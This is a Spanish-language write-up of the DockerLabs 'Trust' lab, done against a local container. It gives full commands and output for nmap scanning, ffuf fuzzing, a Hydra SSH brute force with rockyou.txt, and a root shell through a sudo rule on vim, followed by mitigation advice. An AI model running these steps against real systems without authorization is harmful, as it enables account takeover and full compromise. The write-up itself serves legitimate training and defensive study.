# DockerLabs — Trust

![Dificultad](https://img.shields.io/badge/Dificultad-Muy%20F%C3%A1cil-brightgreen)
![Plataforma](https://img.shields.io/badge/Plataforma-DockerLabs-blue)
![Sistema](https://img.shields.io/badge/Sistema-Linux-black)
![Root](https://img.shields.io/badge/Acceso-root-red)

Writeup del laboratorio **Trust** de [DockerLabs](https://dockerlabs.es/), realizado en un entorno local controlado y con fines exclusivamente educativos.

> **Aviso:** Todas las pruebas se ejecutaron contra un contenedor propio del laboratorio. No utilices estas técnicas en sistemas que no te pertenezcan o para los que no tengas autorización expresa.
>
> **Versión pública:** los secretos hallados durante el laboratorio (usuario y contraseña) aparecen redactados como `[USUARIO]` y `[CONTRASEÑA]` en el texto y difuminados en las capturas.

| Campo | Valor |
|---|---|
| Plataforma | DockerLabs |
| Máquina | Trust |
| Dificultad | Muy Fácil |
| Sistema | Linux (contenedor Debian Bookworm) |
| IP objetivo | `172.17.0.2` |
| Atacante | Kali Linux (`chifay@kali`) |
| Fecha | 21/12/2026 |
| Autor | chifay |

---

## Resumen ejecutivo

| Fase | Resultado |
|---|---|
| Reconocimiento | Puertos `22/tcp` (SSH) y `80/tcp` (HTTP) abiertos |
| Enumeración web | `ffuf` descubre `/secret.php`, que revela el usuario `[USUARIO]` |
| Acceso inicial | Hydra con `rockyou.txt` obtiene credenciales válidas para SSH |
| Enumeración local | `sudo -l` muestra `(ALL) /usr/bin/vim` |
| Escalada de privilegios | Shell escape de Vim (GTFOBins) → `uid=0(root)` |
| Bandera | La máquina no incluye archivo de bandera; el objetivo es obtener root |

**Cadena de ataque:** enumeración web → fuerza bruta SSH → abuso de sudoers (`vim`) → root.

---

## 1. Reconocimiento

### 1.1 Escaneo completo de puertos

Se realizó un escaneo de todos los puertos TCP con Nmap:

```bash
nmap -Pn -p- --min-rate 5000 -T4 172.17.0.2
```

Resultado:

```text
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 56:72:5A:D9:51:6A (Unknown)
```

![Escaneo completo de puertos TCP con Nmap](capturas/01-nmap-portscan.png)

### 1.2 Detección de servicios y versiones

Sobre los puertos abiertos se ejecutó detección de versiones y scripts por defecto:

```bash
nmap -Pn -sV -sC -p22,80 172.17.0.2
```

Hallazgos principales:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u10 (protocol 2.0)
80/tcp open  http    PHP cli server 5.5 or later
|_http-title: Apache2 Debian Default Page: It works
```

![Detección de versiones y scripts con Nmap](capturas/02-nmap-services.png)

La web mostraba la página por defecto de Apache y el servidor parecía ser el servidor embebido de PHP (`php -S`).

---

## 2. Enumeración web

Al solicitar rutas inexistentes **sin extensión**, el servidor devolvía `200 OK` con la página por defecto (`index.html`, `10701` bytes). En cambio, las rutas inexistentes con extensión `.php` devolvían `404`. Aprovechando ese comportamiento se hizo fuzzing de archivos PHP y se filtró el tamaño de la página por defecto:

```bash
ffuf -u http://172.17.0.2/FUZZ.php \
  -w /usr/share/wordlists/dirb/common.txt \
  -mc 200,204,301,302,307,401,403 \
  -fs 10701 -t 50 -s
```

Resultado:

```text
secret
```

Se encontró `http://172.17.0.2/secret.php`. Al inspeccionar su contenido:

```bash
curl -s http://172.17.0.2/secret.php | grep -E '<h1>|<p>'
```

```html
        <h1>Hola [USUARIO],</h1>
        <p>Esta web no se puede hackear.</p>
```

La página oculta filtraba el nombre del usuario del sistema: **`[USUARIO]`**.

![Descubrimiento de secret.php con ffuf y mensaje que revela el usuario](capturas/03-ffuf-secret.png)

---

## 3. Acceso inicial

### 3.1 Fuerza bruta SSH con Hydra

Con el usuario identificado, se lanzó un ataque de diccionario contra SSH usando `rockyou.txt`:

```bash
hydra -l [USUARIO] -P /usr/share/wordlists/rockyou.txt \
  -t 8 -f ssh://172.17.0.2
```

Resultado:

```text
[22][ssh] host: 172.17.0.2   login: [USUARIO]   password: [CONTRASEÑA]
[STATUS] attack finished for 172.17.0.2 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
```

Credenciales válidas encontradas:

| Usuario | Contraseña |
|---|---|
| `[USUARIO]` | `[CONTRASEÑA]` |

![Fuerza bruta SSH con Hydra usando rockyou.txt](capturas/04-hydra-ssh.png)

### 3.2 Acceso por SSH

Con las credenciales obtenidas se accedió por SSH y se confirmó el contexto del usuario:

```bash
ssh [USUARIO]@172.17.0.2
# contraseña: [CONTRASEÑA]

id
```

```text
uid=1000([USUARIO]) gid=1000([USUARIO]) groups=1000([USUARIO])
```

---

## 4. Escalada de privilegios

### 4.1 Enumeración de sudo

Dentro de la sesión SSH se consultaron los privilegios de `sudo`:

```bash
sudo -l
```

```text
Matching Defaults entries for [USUARIO] on ced8151336c9:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User [USUARIO] may run the following commands on ced8151336c9:
    (ALL) /usr/bin/vim
```

El usuario puede ejecutar **`/usr/bin/vim` como root**. Como Vim permite ejecutar comandos del sistema desde su modo Ex (`:!comando`), se trata de un shell escape clásico de [GTFOBins](https://gtfobins.github.io/gtfobins/vim/).

![Sesión SSH, id del usuario y salida de sudo -l](capturas/05-ssh-sudo-l.png)

### 4.2 Explotación de Vim como root

Se ejecutó Vim como root en modo Ex silencioso (`-es`), indicando con `-c` el comando a ejecutar (`:!comando`) y saliendo a continuación (`q!`):

```bash
echo [CONTRASEÑA] | sudo -S /usr/bin/vim -es \
  -c '!id; whoami; hostname' -c 'q!'
```

Resultado:

```text
uid=0(root) gid=0(root) groups=0(root)
root
ced8151336c9
```

Se obtuvo una ejecución de comandos como **root** (`uid=0`).

> Alternativa interactiva: ejecutar `sudo vim`, escribir `:!bash` y pulsar Enter para obtener una shell de root.

![Ejecución de comandos como root a través de Vim y sudo](capturas/06-root-vim.png)

---

## 5. Bandera

Esta máquina de DockerLabs **no incluye un archivo de bandera**. Tras obtener root se comprobó lo siguiente:

- `ls -la /root` solo muestra `.bashrc`, `.cache` y `.profile`; no hay `flag.txt` ni similares.
- Una búsqueda de archivos `*flag*` en el sistema de archivos (excluyendo rutas del sistema como `/usr/share` o `/tmp`) no devuelve resultados.
- Al inspeccionar el artefacto local de la imagen (`trust.tar`), su historial de construcción tampoco contiene ninguna capa que copie una bandera: únicamente crea el usuario `[USUARIO]`, añade la regla de `sudoers`, copia los archivos de `/home/[USUARIO]` y publica `index.html` y `secret.php` en `/var/www/html`.

Por tanto, el objetivo de este laboratorio es **obtener acceso como root**, y la evidencia es `uid=0(root)`.

![Comprobación de /root y búsqueda de archivos de bandera sin resultados](capturas/07-flag-check.png)

---

## 6. Mitigaciones y lecciones aprendidas

| Vector | Recomendación |
|---|---|
| Contraseña SSH débil (contraseña redactada) | Usar contraseñas robustas que no aparezcan en diccionarios; deshabilitar la autenticación por contraseña si se puede (solo claves); aplicar `fail2ban`/rate limiting y no exponer SSH a redes no confiables. |
| Fuga del nombre de usuario en la web | Eliminar páginas de prueba o comentarios con nombres personales; no revelar información interna en respuestas. |
| `sudo` sobre `vim` | Nunca conceder `sudo` sobre editores, pagers o binarios con shell escape. Si se necesita editar archivos concretos como root, usar `sudoedit` restringido o permisos específicos sobre rutas, aplicando mínimo privilegio. |
| Servidor PHP embebido y archivos ocultos | No usar `php -S` en producción; servir solo contenido necesario y revisar que no queden archivos de desarrollo o pruebas accesibles. |

**Conclusión:** una página "secreta" reveló un usuario válido, una contraseña débil permitió el acceso SSH y una regla de `sudoers` demasiado permisiva (`/usr/bin/vim`) llevó directamente a root.

---

## Comandos utilizados

```bash
# Reconocimiento
nmap -Pn -p- --min-rate 5000 -T4 172.17.0.2
nmap -Pn -sV -sC -p22,80 172.17.0.2

# Enumeración web
ffuf -u http://172.17.0.2/FUZZ.php \
  -w /usr/share/wordlists/dirb/common.txt \
  -mc 200,204,301,302,307,401,403 -fs 10701 -t 50 -s
curl -s http://172.17.0.2/secret.php | grep -E '<h1>|<p>'

# Acceso inicial
hydra -l [USUARIO] -P /usr/share/wordlists/rockyou.txt -t 8 -f ssh://172.17.0.2
ssh [USUARIO]@172.17.0.2

# Enumeración local y escalada
id
sudo -l
echo [CONTRASEÑA] | sudo -S /usr/bin/vim -es -c '!id; whoami; hostname' -c 'q!'

# Comprobación de bandera
echo [CONTRASEÑA] | sudo -S /usr/bin/vim -es \
  -c '!ls -la /root; find / -xdev -iname "*flag*" -not -path "/usr/share/*" -not -path "/tmp/*" 2>/dev/null' -c 'q!'
```

---

## Referencias

- [DockerLabs](https://dockerlabs.es/)
- [GTFOBins — vim](https://gtfobins.github.io/gtfobins/vim/)
- [Hydra](https://github.com/vanhauser-thc/thc-hydra)
- [ffuf](https://github.com/ffuf/ffuf)
